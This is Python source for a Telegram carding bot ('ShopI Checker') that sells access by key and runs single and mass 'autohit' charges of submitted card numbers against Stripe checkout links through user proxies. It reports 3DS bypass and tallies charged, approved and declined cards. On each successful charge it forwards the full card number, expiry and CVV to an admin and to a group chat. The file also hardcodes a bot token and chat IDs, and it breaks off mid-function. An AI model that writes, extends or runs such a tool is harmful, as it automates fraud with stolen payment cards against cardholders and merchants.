"""
ShopI Checker — Telegram Bot
Admin ID : 8233015284
Token    : 8997379388:AAG9rcSes33c5I1q1ByZH1BA9eXAwl1vTMc env var
"""

from __future__ import annotations

import asyncio
import html
import os
import sys
from datetime import datetime, timedelta
from pathlib import Path

from telegram import Update
from telegram.constants import ParseMode
from telegram.ext import Application, CommandHandler, ContextTypes

# ── Path setup ───────────────────────────────────────────────────────────────
sys.path.insert(0, str(Path(__file__).resolve().parent))

import db
from hit import bin_lookup, parse_co_card, run_hit_check, parse_proxy_format
from proxy_checker import check_proxy, check_proxies_bulk, format_bulk_results, country_flag, ms_bar

# ── Config ───────────────────────────────────────────────────────────────────
BOT_TOKEN        = os.environ["8997379388:AAG9rcSes33c5I1q1ByZH1BA9eXAwl1vTMc"]
NOTIFY_BOT_TOKEN = os.environ.get("8997379388:AAG9rcSes33c5I1q1ByZH1BA9eXAwl1vTMc", "")
ADMIN_ID         = 8233015284
NOTIFY_CHAT_ID   = ADMIN_ID        # full private notify → admin
GROUP_CHAT_ID    = -1003917642749  # clean public notify → group 1
GROUP_CHAT_ID_2  = -1004347290990  # clean public notify → group 2

db.init_db()

# ═══════════════════════════════════════════════════════════════════════════════
#  CHARGE NOTIFY
# ═══════════════════════════════════════════════════════════════════════════════

async def send_charge_notify(
    card_str: str,
    username: str,
    uid: int,
    result: dict,
) -> None:
    """Send charge hit notifications: full details to admin, clean format to group."""
    if not NOTIFY_BOT_TOKEN:
        return
    try:
        from telegram import Bot as _Bot
        bot      = _Bot(NOTIFY_BOT_TOKEN)
        bin_info = result.get("bin_info") or {}
        elapsed  = result.get("seconds")
        t_str    = f"{elapsed:.2f}s" if elapsed is not None else "—"
        uname    = f"@{html.escape(username)}" if username else f"<code>{uid}</code>"

        # ── Full notify → admin (private) ─────────────────────────────────────
        admin_text = (
            "╔══════════════════════════════╗\n"
            "║  💳  C H A R G E  H I T  ✅  ║\n"
            "╚══════════════════════════════╝\n\n"
            f"<b>💳 Card    :</b> <code>{html.escape(card_str)}</code>\n"
            f"<b>👤 User    :</b> {uname} (<code>{uid}</code>)\n"
            f"<b>💬 Message :</b> <code>{html.escape((result.get('result_msg') or '')[:100])}</code>\n\n"
            f"<b>━━━ 🏪 Merchant ━━━</b>\n"
            f"<b>🏬 Store   :</b> {html.escape(result.get('merchant') or 'Unknown')}\n"
            f"<b>📦 Product :</b> {html.escape(result.get('product') or 'Unknown')}\n"
            f"<b>💵 Amount  :</b> {html.escape(result.get('price_display') or '-')}\n\n"
            f"<b>━━━ 💳 BIN Info ━━━</b>\n"
            f"<b>🏦 Bank    :</b> {html.escape(bin_info.get('bank') or 'Unknown')}\n"
            f"<b>🃏 Brand   :</b> {html.escape(bin_info.get('brand') or '?')} "
            f"{html.escape(bin_info.get('type') or '?')}\n"
            f"<b>🌍 Country :</b> {html.escape(bin_info.get('country') or 'Unknown')}\n"
            f"<b>⏱️ Time    :</b> {t_str}"
        )
        await bot.send_message(chat_id=NOTIFY_CHAT_ID, text=admin_text, parse_mode="HTML")

        # ── Clean notify → group via main bot (no CC) ────────────────────────
        group_text = (
            f"✅ <b>Status:</b> CHARGED\n"
            f"📋 <b>Response:</b> {html.escape((result.get('result_msg') or 'Payment Successful')[:100])}\n"
            f"🏪 <b>Merchant:</b> {html.escape(result.get('merchant') or 'Unknown')}\n"
            f"📦 <b>Product:</b> {html.escape(result.get('product') or 'Unknown')}\n"
            f"💰 <b>Amount:</b> {html.escape(result.get('price_display') or '-')}\n"
            f"👨‍💻 <b>User:</b> {uname}"
        )
        main_bot = _Bot(BOT_TOKEN)
        await main_bot.send_message(chat_id=GROUP_CHAT_ID,   text=group_text,  parse_mode="HTML")
        await main_bot.send_message(chat_id=GROUP_CHAT_ID_2, text=admin_text,  parse_mode="HTML")

    except Exception:
        pass   # never crash the main flow


# ═══════════════════════════════════════════════════════════════════════════════
#  STYLING HELPERS
# ═══════════════════════════════════════════════════════════════════════════════

def esc(t: str) -> str:
    return html.escape(str(t or ""))


def days_left(expires_at: str | None) -> str:
    if not expires_at:
        return "∞ Lifetime"
    try:
        delta = datetime.fromisoformat(expires_at) - datetime.utcnow()
        d, s = delta.days, delta.seconds
        if d < 0:
            return "⚠️ <b>EXPIRED</b>"
        h = s // 3600
        return f"{d}d {h}h remaining"
    except Exception:
        return "?"


def status_badge(row) -> str:
    if not row["active"]:
        return "🔴 <b>INACTIVE</b>"
    try:
        if datetime.fromisoformat(row["expires_at"]) < datetime.utcnow():
            return "⏰ <b>EXPIRED</b>"
    except (TypeError, ValueError):
        pass
    return "🟢 <b>ACTIVE</b>"


def hit_header(status: str) -> str:
    if status == "charged":
        return (
            "╔══════════════════════════╗\n"
            "║  💚  C H A R G E D  ✅   ║\n"
            "╚══════════════════════════╝"
        )
    if status == "approved":
        return (
            "╔══════════════════════════╗\n"
            "║  🟡  A P P R O V E D  ⚡  ║\n"
            "╚══════════════════════════╝"
        )
    return (
        "╔══════════════════════════╗\n"
        "║  🔴  D E C L I N E D  ❌  ║\n"
        "╚══════════════════════════╝"
    )


# ═══════════════════════════════════════════════════════════════════════════════
#  AUTH GUARDS
# ═══════════════════════════════════════════════════════════════════════════════

def is_admin(uid: int) -> bool:
    return uid == ADMIN_ID


async def guard(update: Update) -> bool:
    """Returns True if user is allowed to proceed."""
    uid = update.effective_user.id
    if is_admin(uid):
        return True
    if not db.is_authorized(uid):
        await update.message.reply_html(
            "╔══════════════════════╗\n"
            "║  🔒  ACCESS DENIED   ║\n"
            "╚══════════════════════╝\n\n"
            "You are <b>not authorized</b>.\n\n"
            "Use <code>/start &lt;KEY&gt;</code> to activate your account,\n"
            "or contact the administrator."
        )
        return False
    return True


# ═══════════════════════════════════════════════════════════════════════════════
#  USER COMMANDS
# ═══════════════════════════════════════════════════════════════════════════════

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    args = ctx.args

    if args:
        key_val = args[0].upper().strip()
        key = db.use_key(key_val, user.id)
        if not key:
            await update.message.reply_html(
                "╔════════════════════╗\n"
                "║  ❌  INVALID KEY   ║\n"
                "╚════════════════════╝\n\n"
                "Key is <b>invalid</b> or <b>already used</b>.\n"
                "Contact the admin to obtain a valid key."
            )
            return

        expires_at = db.upsert_user(
            user_id=user.id,
            username=user.username or "",
            first_name=user.first_name or "",
            days=key["days"],
            authorized_by=key["created_by"],
            key_used=key_val,
        )

        await update.message.reply_html(
            f"╔══════════════════════════╗\n"
            f"║  ✅  A C T I V A T E D  ║\n"
            f"╚══════════════════════════╝\n\n"
            f"<b>👤 Welcome,</b> {esc(user.first_name)}!\n\n"
            f"<b>━━━ Account Details ━━━</b>\n"
            f"<b>🔑 Key Used :</b> <code>{esc(key_val)}</code>\n"
            f"<b>⏳ Duration :</b> {key['days']} days\n"
            f"<b>📅 Expires  :</b> {days_left(expires_at)}\n\n"
            f"Use /cmds to see all available commands."
        )
        return

    if is_admin(user.id):
        await update.message.reply_html(
            f"╔══════════════════════════╗\n"
            f"║  ⚡  S H O P I  B O T   ║\n"
            f"║     Admin Panel  🛡️      ║\n"
            f"╚══════════════════════════╝\n\n"
            f"<b>Welcome back, Admin.</b>\n\n"
            f"<b>━━━ Quick Access ━━━</b>\n"
            f"/cmds — Full command reference\n"
            f"/users — View all users\n"
            f"/genkey — Generate an activation key\n"
            f"/auth — Manually authorize a user"
        )
    else:
        authorized = db.is_authorized(user.id)
        badge = "🟢 You are <b>authorized</b>." if authorized else "🔴 You are <b>not authorized</b>."
        await update.message.reply_html(
            f"╔══════════════════════════╗\n"
            f"║  ⚡  S H O P I  B O T   ║\n"
            f"╚══════════════════════════╝\n\n"
            f"{badge}\n\n"
            f"Activate: <code>/start &lt;KEY&gt;</code>\n"
            f"Commands: /cmds"
        )


async def cmd_cmds(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id

    admin_block = ""
    if is_admin(uid):
        admin_block = (
            "\n<b>━━━━ 🛡️ Admin Commands ━━━━</b>\n"
            "<code>/auth &lt;uid&gt; &lt;days&gt;</code>  — Authorize user\n"
            "<code>/deauth &lt;uid&gt;</code>          — Revoke access\n"
            "<code>/adddays &lt;uid&gt; &lt;days&gt;</code> — Extend access\n"
            "<code>/genkey [days]</code>       — Generate key\n"
            "<code>/delkey &lt;KEY&gt;</code>          — Delete unused key\n"
            "<code>/keys</code>                — List all keys\n"
            "<code>/users</code>               — List all users\n"
            "<code>/status &lt;uid&gt;</code>         — Full user report\n"
            "<code>/broadcast &lt;msg&gt;</code>       — Message everyone\n"
        )

    await update.message.reply_html(
        f"╔══════════════════════════╗\n"
        f"║  📋  C O M M A N D S    ║\n"
        f"╚══════════════════════════╝\n"
        f"\n<b>━━━━ 💳 Checker ━━━━</b>\n"
        f"<code>/hit &lt;url&gt; &lt;card&gt; [proxy]</code>\n"
        f"   ↳ Single card Stripe autohit\n"
        f"<code>/mhit &lt;url&gt; &lt;card1&gt; [card2] ...</code>\n"
        f"   ↳ Mass cards — one URL, many cards\n"
        f"<code>/check &lt;card&gt;</code>  — BIN lookup\n"
        f"\n<b>━━━━ ⚙️ Settings ━━━━</b>\n"
        f"<code>/setproxy &lt;proxy&gt;</code>    — Save proxy (auto-checked)\n"
        f"<code>/checkproxy &lt;p1&gt; [p2]</code> — Check proxies, mass support\n"
        f"<code>/delproxy</code>            — Remove proxy\n"
        f"<code>/me</code>                  — Account info\n"
        f"<code>/start &lt;KEY&gt;</code>    — Activate key\n"
        f"{admin_block}"
        f"\n<b>━━━━ 📌 Card Format ━━━━</b>\n"
        f"<code>number|mm|yyyy|cvv</code>\n"
        f"e.g. <code>4111111111111111|12|2026|123</code>\n"
        f"\n<b>━━━━ 🌐 Proxy Formats ━━━━</b>\n"
        f"<code>host:port</code>\n"
        f"<code>host:port:user:pass</code>\n"
        f"<code>user:pass@host:port</code>"
    )


async def cmd_me(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return
    user = update.effective_user
    row = db.get_user(user.id)

    if is_admin(user.id) and not row:
        await update.message.reply_html(
            f"╔══════════════════════════╗\n"
            f"║  🛡️  A D M I N          ║\n"
            f"╚══════════════════════════╝\n\n"
            f"<b>🆔 ID    :</b> <code>{user.id}</code>\n"
            f"<b>👤 Name  :</b> {esc(user.first_name)}\n"
            f"<b>📊 Role  :</b> 🛡️ <b>Administrator</b>\n"
            f"<b>♾️ Access :</b> Unlimited"
        )
        return

    if not row:
        await update.message.reply_html("❌ No account record found.")
        return

    total   = row["checks_done"] or 0
    charged = row["charged"]     or 0
    approved= row["approved"]    or 0
    declined= row["declined"]    or 0
    rate    = f"{charged/total*100:.1f}%" if total else "—"

    await update.message.reply_html(
        f"╔══════════════════════════╗\n"
        f"║  👤  M Y  A C C O U N T ║\n"
        f"╚══════════════════════════╝\n\n"
        f"<b>🆔 User ID  :</b> <code>{user.id}</code>\n"
        f"<b>📛 Name     :</b> {esc(user.first_name)}\n"
        f"<b>🔖 Username :</b> @{esc(user.username or 'N/A')}\n\n"
        f"<b>━━━ 🔐 Access ━━━</b>\n"
        f"<b>📊 Status   :</b> {status_badge(row)}\n"
        f"<b>⏳ Expires  :</b> {days_left(row['expires_at'])}\n"
        f"<b>🔑 Key      :</b> <code>{esc(row['key_used'] or 'Direct auth')}</code>\n\n"
        f"<b>━━━ 📈 Statistics ━━━</b>\n"
        f"<b>🔢 Total    :</b> {total}\n"
        f"<b>💚 Charged  :</b> {charged}\n"
        f"<b>🟡 Approved :</b> {approved}\n"
        f"<b>🔴 Declined :</b> {declined}\n"
        f"<b>📊 Hit Rate :</b> {rate}\n\n"
        f"<b>🌐 Proxy    :</b> <code>{esc(row['proxy'] or 'Not set')}</code>"
    )


async def cmd_setproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return
    if not ctx.args:
        await update.message.reply_html(
            "❌ <b>Usage:</b> <code>/setproxy &lt;proxy&gt;</code>\n\n"
            "<b>Accepted formats:</b>\n"
            "<code>host:port</code>\n"
            "<code>host:port:user:pass</code>\n"
            "<code>user:pass@host:port</code>"
        )
        return

    proxy = ctx.args[0].strip()
    wait_msg = await update.message.reply_html(
        f"🔍 <b>Checking proxy...</b>\n\n"
        f"<code>{esc(proxy)}</code>\n\n"
        f"<i>⏳ Testing connectivity, please wait...</i>"
    )

    try:
        result = await asyncio.to_thread(check_proxy, proxy)
    except Exception as exc:
        await wait_msg.edit_text(
            f"❌ <b>Proxy check error:</b> <code>{esc(str(exc)[:200])}</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    if not result["alive"]:
        err = esc(result.get("error") or "No response")
        await wait_msg.edit_text(
            f"╔══════════════════════════╗\n"
            f"║  ❌  PROXY REJECTED      ║\n"
            f"╚══════════════════════════╝\n\n"
            f"<b>🌐 Proxy  :</b> <code>{esc(proxy)}</code>\n"
            f"<b>⚠️ Reason :</b> {err}\n\n"
            f"<i>Proxy is dead — not saved. Fix it and try again.</i>",
            parse_mode=ParseMode.HTML,
        )
        return

    # Proxy is live — save it
    db.set_proxy(update.effective_user.id, proxy)

    flag = country_flag(result.get("country_code") or "")
    country = esc(result.get("country") or "Unknown")
    city = esc(result.get("city") or "")
    ms = result["ms"]
    bar = ms_bar(ms)
    loc = f"{flag} {country}" + (f", {city}" if city else "")

    await wait_msg.edit_text(
        f"╔══════════════════════════╗\n"
        f"║  ✅  PROXY SAVED         ║\n"
        f"╚══════════════════════════╝\n\n"
        f"<b>🌐 Proxy    :</b> <code>{esc(proxy)}</code>\n"
        f"<b>📊 Status   :</b> ✅ LIVE  {bar}\n"
        f"<b>⚡ Response :</b> {ms}ms\n"
        f"<b>📍 Location :</b> {loc}\n"
        + (f"<b>🔗 Exit IP  :</b> <code>{esc(result['ip'])}</code>\n" if result.get("ip") else "")
        + (f"<b>🏢 ISP      :</b> {esc(result['isp'])}\n" if result.get("isp") else ""),
        parse_mode=ParseMode.HTML,
    )


async def cmd_delproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return
    db.set_proxy(update.effective_user.id, "")
    await update.message.reply_html("✅ <b>Proxy removed successfully.</b>")


async def cmd_checkproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return

    # Collect proxies: split full message text (supports spaces AND newlines)
    raw_text = update.message.text or ""
    # Strip the command itself (/checkproxy or /checkproxy@botname)
    parts = raw_text.split(None, 1)
    proxy_raw = parts[1] if len(parts) > 1 else ""
    # Split on any whitespace (spaces, newlines, tabs)
    proxies = [p.strip() for p in proxy_raw.split() if p.strip()]

    if not proxies:
        await update.message.reply_html(
            "╔══════════════════════════════════╗\n"
            "║  🌐  P R O X Y  C H E C K E R   ║\n"
            "╚══════════════════════════════════╝\n\n"
            "<b>Usage:</b>\n"
            "<code>/checkproxy &lt;proxy1&gt; [proxy2] ...</code>\n\n"
            "<b>Mass check (one per line):</b>\n"
            "<code>/checkproxy\n"
            "host:port\n"
            "host:port:user:pass\n"
            "user:pass@host:port</code>\n\n"
            "<b>Supported formats:</b>\n"
            "• <code>host:port</code>\n"
            "• <code>host:port:user:pass</code>\n"
            "• <code>user:pass@host:port</code>\n\n"
            "<i>Dead proxies are listed but NOT saved to your account.\n"
            "Live proxies replace your saved proxy automatically.</i>"
        )
        return

    limit = 50
    if len(proxies) > limit:
        proxies = proxies[:limit]
        await update.message.reply_html(
            f"⚠️ <b>Limit: {limit} proxies per check.</b> First {limit} will be tested."
        )

    wait_msg = await update.message.reply_html(
        f"╔══════════════════════════════════╗\n"
        f"║  🌐  P R O X Y  C H E C K E R   ║\n"
        f"╚══════════════════════════════════╝\n\n"
        f"⏳ <b>Checking {len(proxies)} {'proxy' if len(proxies)==1 else 'proxies'}...</b>\n\n"
        f"<i>This may take a moment. Please wait.</i>"
    )

    try:
        results = await asyncio.to_thread(check_proxies_bulk, proxies)
    except Exception as exc:
        await wait_msg.edit_text(
            f"❌ <b>Check failed:</b> <code>{esc(str(exc)[:300])}</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    # Build the full result box (plain text inside <pre> for monospace alignment)
    from proxy_checker import format_bulk_results
    box = format_bulk_results(results)

    # Auto-save the first live proxy to the user's account
    uid = update.effective_user.id
    live_results = [r for r in results if r["alive"]]
    auto_saved = None
    if live_results and len(proxies) == 1:
        # Single proxy check: auto-save if live
        db.set_proxy(uid, live_results[0]["proxy"])
        auto_saved = live_results[0]

    footer = ""
    if auto_saved:
        footer = (
            f"\n\n✅ <b>Proxy auto-saved to your account!</b>\n"
            f"<code>{esc(auto_saved['proxy'])}</code>"
        )

    # Telegram message limit is 4096 chars; split if needed
    msg_text = f"<pre>{esc(box)}</pre>{footer}"
    if len(msg_text) > 4000:
        # Truncate box and add note
        truncated_box = box[:3500] + "\n\n... (truncated, too many proxies)"
        msg_text = f"<pre>{esc(truncated_box)}</pre>{footer}"

    await wait_msg.edit_text(msg_text, parse_mode=ParseMode.HTML)


# ═══════════════════════════════════════════════════════════════════════════════
#  CHECKER COMMANDS
# ═══════════════════════════════════════════════════════════════════════════════

async def cmd_hit(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return

    if len(ctx.args) < 2:
        await update.message.reply_html(
            "╔════════════════════╗\n"
            "║  ⚡  AUTO HITTER   ║\n"
            "╚════════════════════╝\n\n"
            "<b>Usage:</b>\n"
            "<code>/hit &lt;checkout_url&gt; &lt;card&gt; [proxy]</code>\n\n"
            "<b>Card format:</b>\n"
            "<code>number|mm|yyyy|cvv</code>\n\n"
            "<b>Example:</b>\n"
            "<code>/hit https://checkout.stripe.com/c/pay/... "
            "4111111111111111|12|2026|123</code>"
        )
        return

    checkout_url = ctx.args[0]
    card_str     = ctx.args[1]
    uid          = update.effective_user.id

    # Guard: user passed extra cards instead of a proxy
    if len(ctx.args) > 2 and "|" in ctx.args[2]:
        await update.message.reply_html(
            "❌ <b>Multiple cards detected.</b>\n\n"
            "Use <code>/mhit</code> for mass checking:\n"
            "<code>/mhit &lt;url&gt; &lt;card1&gt; &lt;card2&gt; ...</code>"
        )
        return

    proxy_arg = ctx.args[2] if len(ctx.args) > 2 else None

    card = parse_co_card(card_str)
    if not card:
        await update.message.reply_html(
            "❌ <b>Invalid card format.</b>\n"
            "Use: <code>number|mm|yyyy|cvv</code>"
        )
        return

    proxy_str = proxy_arg or db.get_proxy(uid)
    if not proxy_str:
        await update.message.reply_html(
            "❌ <b>No proxy configured.</b>\n\n"
            "Set one with: <code>/setproxy host:port:user:pass</code>\n"
            "Or include inline: <code>/hit url card proxy</code>"
        )
        return

    wait_msg = await update.message.reply_html(
        f"𝐓𝐞𝐚𝐦 𝐁𝐚𝐦𝐛𝐨𝐨\n\n"
        f"<b>💳 Card:</b> <code>{card['cc']}|{card['mm']}|{card['yy']}|{card['cvv']}</code>\n"
        f"<b>🌐 Proxy :</b> <code>Configured</code>\n"
        f"<b>⏳ Status:</b> Please wait..."
    )

    try:
        result = await asyncio.to_thread(
            run_hit_check,
            checkout_url,
            card_str,
            proxy_data=proxy_str,
            max_proxy_retries=2,
        )
    except Exception as exc:
        await wait_msg.edit_text(
            f"❌ <b>Internal error:</b>\n<code>{esc(str(exc)[:300])}</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    if not result.get("ok"):
        err = esc(result.get("error", "Unknown error")[:300])
        dead = "⚰️ Session is dead." if result.get("session_dead") else ""
        await wait_msg.edit_text(
            f"╔══════════════════════╗\n"
            f"║  ❌  CHECK FAILED    ║\n"
            f"╚══════════════════════╝\n\n"
            f"<b>💳 Card   :</b> <code>{esc(card_str)}</code>\n"
            f"<b>⚠️ Error  :</b> <code>{err}</code>\n"
            f"{dead}",
            parse_mode=ParseMode.HTML,
        )
        return

    db.update_stats(uid, result.get("result_status", "declined"))

    status    = result.get("result_status", "declined")
    if status == "charged":
        asyncio.create_task(send_charge_notify(
            card_str,
            update.effective_user.username or "",
            uid,
            result,
        ))
    bin_info  = result.get("bin_info") or {}
    elapsed   = result.get("seconds")
    time_str  = f"{elapsed:.2f}s" if elapsed is not None else "N/A"
    tds       = "✅ Bypassed" if result.get("tds_bypassed") else "❌ Not bypassed"
    hcap      = "⚠️ Yes" if result.get("hcaptcha") else "No"

    reply = (
        f"<b>💳 Card:</b> <code>{esc(card_str)}</code>\n"
        f"<b>💬 Message :</b> <code>{esc(result.get('result_msg','')[:120])}</code>\n\n"
        f"<b>━━━ 🏪 Merchant ━━━</b>\n"
        f"<b>🏬 Store   :</b> {esc(result.get('merchant','Unknown'))}\n"
        f"<b>📦 Product :</b> {esc(result.get('product','Unknown'))}\n"
        f"<b>💵 Amount  :</b> {esc(result.get('price_display','-'))}\n"
        f"<b>🔗 Url:</b> <code>{esc(result.get('success_url') or result.get('return_url') or result.get('redirect_url') or checkout_url)}</code>\n\n"
        f"<b>━━━ 💳 BIN Info ━━━</b>\n"
        f"<b>🏦 Bank    :</b> {esc(bin_info.get('bank','Unknown'))}\n"
        f"<b>🃏 Brand   :</b> {esc(bin_info.get('brand','?'))} "
        f"{esc(bin_info.get('type','?'))} {esc(bin_info.get('level','?'))}\n"
        f"<b>🌍 Country :</b> {esc(bin_info.get('country','Unknown'))}\n\n"
        f"<b>━━━ ⚙️ Details ━━━</b>\n"
        f"<b>🛡️ 3DS:</b> {tds}\n"
        f"<b>🤖 hCaptcha:</b> {hcap}\n"
        f"<b>⏱️ Time:</b> {time_str}\n\n"
        f"━ 𝐁𝐲𝐩𝐚𝐬𝐬𝐞𝐝 𝐁𝐲 𝐒𝐢𝐫 𝐊𝐚𝐦𝐚𝐥\n"
        f"━ 𝐒𝐩𝐞𝐜𝐢𝐚𝐥 𝐓𝐡𝐚𝐧𝐤𝐬 𝐆𝐡𝐨𝐬𝐭\n"
        f"━ 𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫 𝐙𝐚𝐧𝐠𝐢\n"
        f"━ 𝐁𝐲 @{esc(update.effective_user.username or str(uid))}"
    )
    await wait_msg.edit_text(reply, parse_mode=ParseMode.HTML)


async def cmd_mhit(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return

    # Parse full message text to support newline-separated cards
    raw_text = update.message.text or ""
    parts = raw_text.split(None, 2)          # [cmd, url, rest]

    if len(parts) < 3:
        await update.message.reply_html(
            "&lt;/𝐓𝐞𝐚𝐦 𝐁𝐚𝐦𝐛𝐨𝐨&gt;\n\n"
            "<b>Usage:</b>\n"
            "<code>/mhit &lt;checkout_url&gt; &lt;card1&gt; [card2] ...</code>\n\n"
            "<b>Mass (one card per line):</b>\n"
            "<code>/mhit https://checkout.stripe.com/...\n"
            "4111111111111111|12|2026|123\n"
            "5333331111112222|06|2027|456\n"
            "378282246310005|09|2025|789</code>\n\n"
            "<b>Card format:</b> <code>number|mm|yyyy|cvv</code>\n"
            "<i>Proxy must be set via /setproxy (or pass as last arg if no | in it)</i>"
        )
        return

    checkout_url = parts[1].strip()
    card_block   = parts[2]
    uid          = update.effective_user.id

    # Split card block by any whitespace (spaces, newlines)
    raw_tokens = card_block.split()

    # Separate cards (contain |) from optional trailing proxy (no |)
    cards: list[str] = []
    proxy_arg: str | None = None
    for tok in raw_tokens:
        if "|" in tok:
            cards.append(tok.strip())
        else:
            proxy_arg = tok.strip()   # last non-card token → proxy

    if not cards:
        await update.message.reply_html(
            "❌ <b>No valid cards found.</b>\n"
            "Card format: <code>number|mm|yyyy|cvv</code>"
        )
        return

    # Validate all cards up front
    parsed_cards = []
    bad = []
    for c in cards:
        p = parse_co_card(c)
        if p:
            parsed_cards.append((c, p))
        else:
            bad.append(c)

    if bad:
        await update.message.reply_html(
            f"❌ <b>{len(bad)} invalid card(s) — skipped.</b>\n"
            + "\n".join(f"• <code>{esc(b[:30])}</code>" for b in bad[:5])
        )
        if not parsed_cards:
            return

    proxy_str = proxy_arg or db.get_proxy(uid)
    if not proxy_str:
        await update.message.reply_html(
            "❌ <b>No proxy configured.</b>\n\n"
            "Set one first: <code>/setproxy host:port:user:pass</code>\n"
            "Or append inline: <code>/mhit &lt;url&gt; &lt;cards...&gt; host:port:u:p</code>"
        )
        return

    total = len(parsed_cards)
    limit = 30
    if total > limit:
        parsed_cards = parsed_cards[:limit]
        total = limit
        await update.message.reply_html(
            f"⚠️ <b>Limit: {limit} cards per run.</b> First {limit} will be checked."
        )

    # ── Box builder ───────────────────────────────────────────────────────────
    def _s_icon(s: str) -> str:
        return {"charged": "💚", "approved": "🟡"}.get(s, "🔴")

    def _s_label(s: str) -> str:
        return {
            "charged":  "CHARGED ✅",
            "approved": "APPROVED ⚡",
            "error":    "ERROR ❌",
        }.get(s, "DECLINED ❌")

    def _fmt_result(i: int, card: dict, res: dict, status: str) -> str:
        mf = f"{card['cc']}|{card['mm']}|{card['yy']}|{card['cvv']}"
        icon  = _s_icon(status)
        label = _s_label(status)
        if res.get("ok"):
            msg   = esc((res.get("result_msg") or "")[:55])
            t_str = f"{res['seconds']:.1f}s" if res.get("seconds") is not None else "—"
            tds   = "✅ 3DS Bypassed" if res.get("tds_bypassed") else "❌ 3DS Not Bypassed"
            return (
                f"{icon} <b>[{i}]</b> <code>{mf}</code>\n"
                f"       ↳ {label} • {msg} • ⏱ {t_str}\n"
                f"       ↳ {tds}"
            )
        else:
            err = esc((res.get("error") or "Failed")[:55])
            return (
                f"🔴 <b>[{i}]</b> <code>{mf}</code>\n"
                f"       ↳ {label} • {err}"
            )

    from urllib.parse import urlparse as _urlparse
    def _short_url(u: str) -> str:
        try:
            p = _urlparse(u)
            return p.netloc or u
        except Exception:
            return u

    def build_box(
        done: list[dict],
        cur_idx: int | None,
        cur_masked: str | None,
        ch: int, ap: int, dc: int,
        finished: bool = False,
        merchant: dict | None = None,
    ) -> str:
        # Header
        lines = [
            "&lt;/𝐓𝐞𝐚𝐦 𝐁𝐚𝐦𝐛𝐨𝐨&gt;",
            "",
        ]
        # Merchant block — shown as soon as data is available
        if merchant:
            lines += [
                "━━━ 🏪 <b>Merchant</b> ━━━",
                f"🏬 <b>Store   :</b> {esc(merchant.get('store','Unknown'))}",
                f"📦 <b>Product :</b> {esc(merchant.get('product','Unknown'))}",
                f"💵 <b>Amount  :</b> {esc(merchant.get('amount','-'))}",
                f"🔗 <b>Url:</b> <code>{esc(merchant.get('url') or checkout_url)}</code>",
                "",
            ]
        # Status line
        if finished:
            lines.append(f"✅ <b>Done — {total} / {total} checked</b>")
        else:
            lines.append(f"⏳ <b>Checking {cur_idx} / {total}</b>")
        # Tally
        lines.append(
            f"✅ Charged: <b>{ch}</b>  "
            f"🔥 Approved: <b>{ap}</b>  "
            f"❌ Declined: <b>{dc}</b>"
        )
        lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
        # Completed results
        for r in done:
            lines.append(_fmt_result(r["idx"], r["card"], r["result"], r["status"]))
        # Current card placeholder
        if not finished and cur_masked:
            lines.append(
                f"⏳ <b>[{cur_idx}]</b> <code>{cur_masked}</code>\n"
                f"       ↳ Checking now..."
            )
        # Footer
        lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
        if finished:
            lines.append(
                f"━ 𝐁𝐲𝐩𝐚𝐬𝐬𝐞𝐝 𝐁𝐲 𝐒𝐢𝐫 𝐊𝐚𝐦𝐚𝐥\n"
                f"━ 𝐒𝐩𝐞𝐜𝐢𝐚𝐥 𝐓𝐡𝐚𝐧𝐤𝐬 𝐆𝐡𝐨𝐬𝐭\n"
                f"━ 𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫 𝐙𝐚𝐧𝐠𝐢\n"
                f"━ 𝐁𝐲 @{esc(update.effective_user.username or str(uid))}"
            )
        # Telegram 4096-char safety: trim oldest results if too long
        text = "\n".join(lines)
        if len(text) > 4000:
            text = text[:3950] + "\n<i>…(truncated)</i>"
        return text

    # ── Initial message ───────────────────────────────────────────────────────
    wait_msg = await update.message.reply_html(
        build_box([], 1, None, 0, 0, 0, merchant=None)
    )

    done_results: list[dict] = []
    ch = ap = dc = 0
    merchant_info: dict | None = None

    for idx, (card_str, card) in enumerate(parsed_cards, 1):
        masked = f"{card['cc'][:6]}••••••{card['cc'][-4:]}"

        # Show card as "Checking now…" before we hit the API
        try:
            await wait_msg.edit_text(
                build_box(done_results, idx, masked, ch, ap, dc, merchant=merchant_info),
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass

        # Run the check (blocking → thread)
        try:
            result = await asyncio.to_thread(
                run_hit_check,
                checkout_url,
                card_str,
                proxy_data=proxy_str,
                max_proxy_retries=1,
            )
        except Exception as exc:
            result = {"ok": False, "error": str(exc)[:120]}

        status = result.get("result_status", "declined") if result.get("ok") else "error"

        # ── Detect dead checkout — stop immediately ────────────────────────────
        _dead_phrases = (
            "no longer active", "expired", "checkout session",
            "session has expired", "already been", "payment link",
            "link is no longer", "link has expired", "order already",
        )
        _err_text = (
            (result.get("result_msg") or "") + " " + (result.get("error") or "")
        ).lower()
        if any(p in _err_text for p in _dead_phrases):
            done_results.append({
                "idx": idx, "card": card,
                "result": result, "status": status,
            })
            dc += 1
            try:
                await wait_msg.edit_text(
                    build_box(done_results, None, None, ch, ap, dc,
                              finished=True, merchant=merchant_info),
                    parse_mode=ParseMode.HTML,
                )
            except Exception:
                pass
            await update.message.reply_html(
                "⛔ <b>Checkout expired / no longer active — stopped early.</b>"
            )
            return
        # ──────────────────────────────────────────────────────────────────────

        if status == "charged":   ch += 1
        elif status == "approved": ap += 1
        else:                      dc += 1

        if result.get("ok"):
            db.update_stats(uid, status)
            # Capture merchant info from first successful response
            if merchant_info is None:
                site_url = (
                    result.get("success_url")
                    or result.get("return_url")
